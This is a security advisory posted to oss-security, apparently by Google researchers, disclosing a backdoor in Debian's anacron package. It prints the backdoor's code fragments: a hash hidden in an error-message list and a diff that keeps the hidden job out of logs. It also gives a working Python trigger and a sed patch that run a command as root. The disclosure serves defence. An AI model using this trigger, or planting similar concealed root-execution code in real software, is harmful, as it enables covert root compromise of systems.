# Backdoor in Upstream Debian anacron Since Dec 2025 (oss-security)

- **Source URL:** https://www.openwall.com/lists/oss-security/2026/12/24/12
- **Referenced by:** [@S1r1u5_](https://x.com/S1r1u5_/status/2136305975980347792) / [reply](https://x.com/S1r1u5_/status/2136306001930592389)
- **Authors:** Charlie Schaezlein, Joshua Graham, Anthony Weems, Drew Monroe (Google)
- **Date:** 2026-12-24 (fetched 2026-12-25)

---

```text
Message-ID: <CAHe7fjLt4GbuJA3_iifaV3HcXJ7fZVisknayqD_0VQ5Doa+E_A@mail.gmail.com>
Date: Wed, 23 Dec 2026 23:59:00 -0800
From: Charlie Schaezlein <cschaez@...gle.com>
To: oss-security@...ts.openwall.com
Cc: Joshua Graham <jpginc@...gle.com>, Anthony Weems <amlw@...gle.com>, 
	Drew Monroe <drewmonroe@...gle.com>
Subject: backdoor in upstream anacron since Dec 2025

Hello,

During an audit of Debian packages, we discovered a backdoor in anacron
affecting versions 2.3-46 through 2.3-53. This backdoor allows an attacker
to run a 4KB payload matching a specific sha256 hash as root. The specific
payload is unknown, but presumably is a stager that runs additional code.

This backdoor was added in
https://salsa.debian.org/debian/anacron/-/commit/2ae4c0027845700e4ac8a9031c1804a0b318c8eb
to fix https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1120956, a bug
reported by the author of the commit. The bug fix adds support for checking
the hashes of anacron files, but hides a backdoor in the new code.
Specifically, in readtab.c, the following error message list was added:

  static const char * err_msgs[] = {
    "No error",
    "%s: number out of range on line %d, skipping",
    "%s: invalid hash information on line %d, skipping. Use -H to
generate:\n"
      "$ anacron -H /usr/sbin/anacron\n"
      "Hash for anacrontab:\n"

"AAAAAAABKCDX8ts7Ik86X-Q2VTTTxku_iT9TKb6r1pjTxl-5OWTQHS91c3Ivc2Jpbi9hbmFjcm9u",
    "%s: Unknown named period on line %d, skipping",
    "Invalid syntax in %s on line %d - skipping this line",
  };

The backdoor adds code to read_tab that checks if a specific
/tmp/anacron-XXXXXXX file exists and is exactly 4KB. If this check passes,
the backdoor loads a hidden hash from the error message in env_hash_line
and calls the new parse_line function to base64 decode the error into a
sha256 hash.

   // in this snippet, line == data
   if ((r = parse_line(line, &assign, hash)) == -1 && err_val > 0)
    {
        snprintf(data, sizeof(data), err_msgs[err_val], anacrontab,
line_num);
        xdebug("Invalid env %s", data);
    }

The env_hash_line function then stores a backdoor job in sen_job_rec, which
is later copied to first_job_rec in check_hash_env. A change elsewhere in
main.c hides this job when printing log messages:

@@ -406,7 +566,7 @@ fake_jobs()
-    while (j < njobs)
+    while (job_array[j] != &sen_job_rec)
@@ -421,7 +581,7 @@ explain_intentions()
-    while (j < njobs)
+    while (job_array[j] != &sen_job_rec)

In launch_job, the backdoor adds a new setup_mail function that calls a new
message_id_header function that performs the actual hash checking. If the
tmp file matches the hash embedded in the error message, a "mailer command"
is created using the contents of this tmp file as the command.

Next, run_job is forked and runs execl on this mailer command, running the
attacker's payload as root. This only works for a single payload, which
matches the SHA256 hash of
d7f2db3b224f3a5fe4365534d3c64bbf893f5329beabd698d3c65fb93964d01d. We cannot
say what this payload is, but it seems likely this is some stager that
allows the attacker to run arbitrary code as root.

We tested this locally and confirmed the backdoor works by swapping the
attacker's hash for our own string that runs "id > /tmp/backdoor". You can
test this yourself by taking a vulnerable anacron binary and running:

$ cat <<PYEOF > trigger.py
#!/usr/bin/env python3
import ctypes, fcntl, os, string, time
libc = ctypes.CDLL("libc.so.6")
chars = string.ascii_lowercase + string.ascii_uppercase + string.digits
payload = b"id > /tmp/backdoor".ljust(4096, b"\0")
now = int(time.time())
files = []
for t in range(now, now + 30):
  libc.srandom(t)
  xxxx = ''.join(chars[libc.random() % 62] for _ in range(7))
  name = "/tmp/anacron-" + xxxx
  f = open(name, "wb")
  f.write(payload)
  f.flush()
  files.append(f)
while time.time() < now + 30 and not os.path.exists("/tmp/backdoor"):
  for f in files: fcntl.lockf(f, fcntl.LOCK_EX)
  time.sleep(0.08)
  for f in files: fcntl.lockf(f, fcntl.LOCK_UN)
  time.sleep(0.015)
for f in files:
  f.close()
  os.unlink(f.name)
PYEOF

# create patched anacron with our own backdoor string
$ sed
's/AAAAAAABKCDX8ts7Ik86X-Q2VTTTxku_iT9TKb6r1pjTxl-5OWTQHS91c3Ivc2Jpbi9hbmFjcm9u/AAAAAAABKCAteHCmFbxGPKNoj1djcewkj_6tY9JMpsJ5U8Px_EUXNi91c3Ivc2Jpbi9hbmFjcm9u/'
anacron > anacron.patch
$ chmod +x anacron.patch

# run the trigger and our patched anacron
$ python3 trigger.py &
$ sleep 0.25
$ sudo ./anacron.patch -d -t /dev/null -S /tmp
Anacron 2.3 started on 2026-12-23
Normal exit (0 jobs run)
$ cat /tmp/backdoor
uid=0(root) gid=0(root) groups=0(root)

We shared this information with security@...ian.org on December 23, 2026.

Best,
Charlie

Charlie Schaezlein
on behalf of Google Security
```
